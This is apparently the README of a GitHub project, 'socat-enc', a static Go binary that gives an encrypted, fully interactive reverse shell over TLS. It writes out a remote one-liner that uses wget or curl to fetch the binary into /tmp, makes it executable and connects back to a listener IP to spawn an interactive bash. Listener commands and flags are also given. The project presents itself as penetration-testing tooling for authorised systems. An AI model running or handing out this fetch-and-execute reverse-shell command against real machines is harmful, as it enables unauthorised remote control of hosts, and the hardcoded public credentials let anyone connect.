# socat-enc: encrypted interactive TTY listener + minimal one-liner

A single static Linux/amd64 binary that provides the Method 2-style fully
interactive TTY from [ropnop's post](https://blog.ropnop.com/upgrading-simple-shells-to-fully-interactive-ttys/)
over TLS. The listener's certificate fingerprint and authentication token are
hardcoded into the binary, so the remote one-liner needs only a host and
optional port.

- **Listener:** run the binary on your machine. It loads its embedded TLS
  certificate/key and token, prints a minimal remote one-liner, accepts one
  authenticated connection, and attaches the remote PTY to your local TTY.
- **Remote:** the one-liner downloads the same binary from the GitHub release
  and runs `/tmp/socat-enc HOST[:PORT]` with no `--fingerprint`, `--token`, or
  `connect` flags.

The binary is statically linked (`CGO_ENABLED=0`) and needs no `socat`,
OpenSSL CLI, CA files, or client keys.

## Minimal remote one-liner

The listener prints this shape (fresh host/port values only; credentials are
already in the binary):

```bash
(wget -qO /tmp/socat-enc https://github.com/renz0kuken9/socat-enc/releases/latest/download/socat-enc-linux-amd64 || curl -fsSL https://github.com/renz0kuken9/socat-enc/releases/latest/download/socat-enc-linux-amd64 -o /tmp/socat-enc) && chmod +x /tmp/socat-enc && /tmp/socat-enc 10.0.3.4
```

- No `--fingerprint`, `--token`, `--shell`, or `connect` option is needed.
- Port defaults to `4444`; if the listener uses another port, the generated
  target is `HOST:PORT` (or `[IPv6]:PORT`).
- The downloader uses `wget`, falling back to `curl`.

## Quick start

On the listener machine:

```bash
curl -fsSL https://github.com/renz0kuken9/socat-enc/releases/latest/download/socat-enc-linux-amd64 -o socat-enc-linux-amd64
chmod +x socat-enc-linux-amd64

# Default mode is listen on 0.0.0.0:4444. Advertise an address the remote can reach:
./socat-enc-linux-amd64 --advertise 10.0.3.4
# or:
./socat-enc-linux-amd64 listen --bind 0.0.0.0 --port 4444 --advertise 10.0.3.4
```

Paste the printed one-liner into the remote shell. The listener becomes a
fully interactive bash TTY: tab completion, history, job control, Ctrl-C,
stderr, TERM fallback, and initial window-size propagation all work over TLS.

## How it works

- `embedded/server.crt` and `embedded/server.key` hold a fixed ECDSA P-256
  certificate/key compiled into the binary with `go:embed`.
- `embedded_config.go` hardcodes the matching certificate SHA-256 fingerprint
  and a 256-bit token. On startup the listener verifies that the embedded
  certificate's hash matches the hardcoded fingerprint.
- In minimal connect mode (`socat-enc HOST[:PORT]`), the client automatically
  uses the embedded fingerprint and token. It connects with TLS 1.2+ (TLS 1.3
  is negotiated by default), pins the exact leaf certificate hash before
  sending the token, and authenticates with `AUTH1 <token>` inside TLS.
- Plaintext clients, clients with a wrong certificate pin, and clients with a
  wrong token are rejected without attaching to the terminal; the listener
  keeps waiting for the real client.
- After authentication, the listener sends its terminal size, switches its
  local TTY to raw mode with echo off, and bridges TLS to the terminal. The
  connector starts `bash -li` in a new PTY with the advertised size and stderr
  merged into it, then restores the local terminal when the session ends.
- One authenticated connection is accepted per listener run.

Optional `--fingerprint HEX` and `--token TOKEN` connect overrides remain for
testing or custom setups; they are not used by the generated one-liner.

## Commands and flags

```text
socat-enc [listen] [flags]              Start the listener (default with no args)
socat-enc HOST[:PORT] [flags]           Minimal connect using embedded credentials
socat-enc connect HOST[:PORT] [flags]   Explicit connect form (also accepts overrides)
socat-enc version
socat-enc help
```

Listen flags:

- `--bind ADDR` — bind address (default `0.0.0.0`)
- `--port PORT` — listen port (default `4444`)
- `--advertise HOST` — hostname/IP placed in the generated one-liner; defaults
  to the bind address if non-wildcard, otherwise the first non-loopback IPv4
  address, falling back to `127.0.0.1`
- `--url URL` — override the binary download URL used in the one-liner

Connect flags:

- `--shell PATH` — shell to run in the remote PTY. Without `--shell`, the
  binary prefers `bash` and falls back to `sh`, `ash`, `dash`, or `zsh`. For
  bare names it searches `PATH` and then `/bin`, `/usr/bin`, `/usr/local/bin`,
  and `/system/bin`, so a restricted `PATH` does not break shell startup.
  `bash` is launched as `-li`; non-bash shells are launched as `-i`.
- `--verbose` — print negotiated TLS version/cipher and PTY size to stderr
- `--fingerprint HEX` — optional override of the embedded SHA-256 pin
- `--token TOKEN` — optional override of the embedded token

Local test:

```bash
# Terminal A:
./socat-enc-linux-amd64 --bind 127.0.0.1 --port 4444 --advertise 127.0.0.1
# Terminal B (minimal form):
./socat-enc-linux-amd64 127.0.0.1
```

## Build

Requires Go 1.26+ (built and tested with Go 1.26.6):

```bash
go mod download
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath \
  -ldflags '-s -w -X main.defaultBinaryURL=https://github.com/renz0kuken9/socat-enc/releases/latest/download/socat-enc-linux-amd64' \
  -o dist/socat-enc-linux-amd64 .
file dist/socat-enc-linux-amd64   # statically linked x86-64 ELF
```

## Tests

```bash
go vet ./...
go test ./...
python3 tests/test_binary.py
```

Latest local run: Go unit tests pass and **4/4 binary integration tests pass**
in `tests/test_binary.py`. Tests write evidence to
`test-artifacts/binary-summary.json` (git-ignored).

Verified behavior:

- The generated one-liner contains the download URL and target, with **no**
  `--fingerprint`, `--token`, `--shell`, or `connect` options.
- Minimal invocation `socat-enc HOST:PORT` (and `HOST`, defaulting to port
  4444) connects using only the embedded credentials.
- Full interactivity: `[ -t 0 ]`, TERM fallback, stderr merged into the PTY,
  37x111 window-size propagation, tab completion, up-arrow history, Ctrl-C
  interrupting `sleep 60` without dropping the session, and job control.
- Shell resolution works when `PATH` does not contain `bash`: the connector
  finds `/bin/bash` (or `/usr/bin/bash`) directly, and an explicit `/bin/sh`
  fallback starts an interactive PTY with `-i`.
- A recording TCP relay sees complete TLS records (handshake +
  ChangeCipherSpec + application_data) and no plaintext canaries; negotiated
  **TLS 1.3 / TLS_AES_128_GCM_SHA256**.
- Plaintext clients, wrong certificate pin, wrong token, malformed arguments,
  bad fingerprints, and non-TTY listener startup are rejected. The listener
  stays alive after failed probes and accepts the real client.
- Embedded config tests verify the certificate hash matches the hardcoded
  fingerprint and cover target parsing and minimal one-liner formatting.

The earlier per-run mTLS socat scripts and tests remain in `scripts/` and
`tests/test_encrypted_socat.py`.

## Security notes and limits

- **The hardcoded credentials are public, not secret.** The certificate,
  private key, fingerprint, and token are in this repository and in the public
  binary. Anyone who downloads the binary and can reach the listener can
  connect. TLS still encrypts shell traffic and validates the pinned
  certificate, but this is a convenience tradeoff for the minimal one-liner,
  not strong access control.
- Credentials cannot be rotated without rebuilding and republishing the
  binary, or using the optional `--fingerprint`/`--token` overrides on a
  custom client.
- Connection metadata (peer IPs, ports, timing, packet sizes) remains visible
  to a network observer.
- The remote side needs `wget` or `curl`, `chmod`, an executable `/tmp`, and a
  POSIX shell (`bash` is preferred; `sh`, `ash`, `dash`, and `zsh` are fallback
  candidates, or use `--shell PATH`).
- Use only on systems you own or are explicitly authorized to test.
